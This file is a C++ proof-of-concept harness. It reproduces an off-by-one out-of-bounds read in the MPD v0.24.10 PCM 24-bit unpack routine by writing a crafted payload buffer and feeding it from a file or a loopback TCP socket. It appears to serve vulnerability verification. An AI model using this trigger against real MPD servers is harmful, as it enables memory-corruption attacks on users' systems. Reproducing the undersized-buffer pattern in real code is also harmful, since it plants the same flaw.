// SPDX-License-Identifier: CC0-1.0
// Scaffolding for the pinned MPD v0.24.10 pcm_unpack_24be sink.
// The sink itself is verbatim pinned source in fn.inc; the only modeled
// production fact is the vulnerable/fixed allocation size in
// src/decoder/plugins/PcmDecoderPlugin.cxx:164 (1365 vs ceil(4096/3)=1366).
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <netinet/in.h>
#include <sys/socket.h>
#include <unistd.h>

#include FN_INC

static constexpr size_t kFifoCapacity = 4096;
static constexpr size_t kUnpackSlots = UNPACK_SLOTS;
static uint8_t src[kFifoCapacity + 2];

static void
run_case(size_t logical_len)
{
	/* Mirrors PcmDecoderPlugin.cxx:160-164 in v0.24.10/v0.24.11. */
	int32_t unpack_buffer[kUnpackSlots];
	volatile int32_t last = 0;

	printf("HARNESS slots=%zu logical_len=%zu tail=%02x%02x%02x\n",
	       kUnpackSlots, logical_len, src[4095], src[4096], src[4097]);
	fflush(stdout);

	pcm_unpack_24be(unpack_buffer, src, src + logical_len);
	last = unpack_buffer[kUnpackSlots - 1];
	printf("HARNESS_DONE last=%08x\n", (unsigned) last);
	fflush(stdout);
}

static void
fill_payload()
{
	memset(src, 0x41, sizeof(src));
	/* Three attacker-chosen HTTP-body bytes at physical offsets
	   4095..4097: the vulnerable loop's final read at src=4095 reads
	   4095, 4096, 4097 even though src_end is 4096. */
	src[4095] = 0x44;
	src[4096] = 0x41;
	src[4097] = 0x42;
}

static int
run_file(const char *path, size_t logical_len)
{
	FILE *f = fopen(path, "rb");
	if (f == nullptr) { perror("fopen"); return 2; }
	size_t n = fread(src, 1, sizeof(src), f);
	fclose(f);
	if (n != sizeof(src)) { printf("BAD_INPUT len=%zu\n", n); return 2; }
	run_case(logical_len);
	return 0;
}

static int
run_tcp(unsigned port, size_t logical_len)
{
	int l = socket(AF_INET, SOCK_STREAM, 0);
	if (l < 0) { perror("socket"); return 2; }
	int one = 1;
	setsockopt(l, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	sockaddr_in addr{};
	addr.sin_family = AF_INET;
	addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	addr.sin_port = htons(port);
	if (bind(l, (sockaddr *) &addr, sizeof(addr)) < 0) { perror("bind"); return 2; }
	if (listen(l, 1) < 0) { perror("listen"); return 2; }
	printf("LISTEN 127.0.0.1:%u\n", port);
	fflush(stdout);
	int c = accept(l, nullptr, nullptr);
	if (c < 0) { perror("accept"); return 2; }
	size_t got = 0;
	while (got < sizeof(src)) {
		ssize_t n = recv(c, src + got, sizeof(src) - got, 0);
		if (n <= 0) break;
		got += (size_t) n;
	}
	close(c);
	close(l);
	if (got != sizeof(src)) { printf("BAD_WIRE len=%zu\n", got); return 2; }
	run_case(logical_len);
	return 0;
}

int
main(int argc, char **argv)
{
	if (argc < 2) { fprintf(stderr, "usage: %s file PATH LEN | tcp PORT LEN | gen PATH\n", argv[0]); return 2; }
	if (strcmp(argv[1], "gen") == 0 && argc == 3) {
		fill_payload();
		FILE *f = fopen(argv[2], "wb");
		if (f == nullptr) { perror("fopen"); return 2; }
		fwrite(src, 1, sizeof(src), f);
		fclose(f);
		return 0;
	}
	if (strcmp(argv[1], "file") == 0 && argc == 4)
		return run_file(argv[2], (size_t) strtoul(argv[3], nullptr, 10));
	if (strcmp(argv[1], "tcp") == 0 && argc == 4)
		return run_tcp((unsigned) strtoul(argv[2], nullptr, 10),
			       (size_t) strtoul(argv[3], nullptr, 10));
	fprintf(stderr, "bad arguments\n");
	return 2;
}
